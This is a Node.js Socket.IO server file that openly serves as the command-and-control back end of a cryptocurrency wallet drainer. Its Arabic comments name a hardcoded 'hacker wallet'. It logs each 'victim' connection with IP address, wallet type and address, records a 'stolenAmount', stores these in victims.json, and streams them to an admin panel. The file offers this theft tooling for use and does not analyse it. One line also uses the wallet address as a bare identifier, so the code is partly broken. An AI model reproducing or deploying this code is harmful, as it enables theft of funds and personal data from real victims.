const express = require('express');
const http = require('http');
const socketIo = require('socket.io');
const bodyParser = require('body-parser');
const fs = require('fs');
const path = require('path');

const app = express();
const server = http.createServer(app);
const io = socketIo(server);
const PORT = process.env.PORT || 3000;

// ***** محفظة المخترق (صاحب العمل) - سيتم عرضها في لوحة التحكم *****
const HACKER_WALLET = "UQCLyoQqM3SqVR3YtFrdqDezWLMYbi_faFB790u_gh7p7H3Z"; 

app.use(bodyParser.json());
app.use(express.static('public'));

const dataDir = path.join(__dirname, 'data');
if (!fs.existsSync(dataDir)) fs.mkdirSync(dataDir, { recursive: true });

const VICTIMS_FILE = path.join(dataDir, 'victims.json');
if (!fs.existsSync(VICTIMS_FILE)) fs.writeFileSync(VICTIMS_FILE, '[]');

io.on('connection', (socket) => {
    console.log(`[+] New connection: ${socket.id}`);
    
    socket.on('victim-action', (data) => {
        const record = {
            id: socket.id,
            action: data.action,
            data: data.payload || {},
            timestamp: new Date().toISOString(),
            ip: socket.handshake.address
        };
        
        if (data.action === 'drainer_activated' && data.payload) {
            const walletType = data.payload.wallet;
            const victimAddress = data.payload.victimAddress || 'Not provided';
            
            // يمكنك هنا وضع رصيد تقديري بناءً على معرفتك
            const estimatedBalance = 15000; // مثال: 15,000 دولار
            
            record.data.walletType = walletType;
            record.data.victimWallet = victimAddress;
            record.data.victimBalance = estimatedBalance;
            record.data.hackerWallet = UQCLyoQqM3SqVR3YtFrdqDezWLMYbi_faFB790u_gh7p7H3Z; 
            record.data.stolenAmount = estimatedBalance;
        }
        
        let victims = JSON.parse(fs.readFileSync(VICTIMS_FILE));
        victims.push(record);
        fs.writeFileSync(VICTIMS_FILE, JSON.stringify(victims, null, 2));
        
        io.emit('new-victim', record);
    });
    
    socket.on('disconnect', () => console.log(`[-] Disconnected: ${socket.id}`));
});

app.get('/logs', (req, res) => res.json(JSON.parse(fs.readFileSync(VICTIMS_FILE))));
app.get('/admin', (req, res) => res.sendFile(path.join(__dirname, 'public', 'admin.html')));

server.listen(PORT, '0.0.0.0', () => {
    console.log(`Server running on port ${PORT}`);
});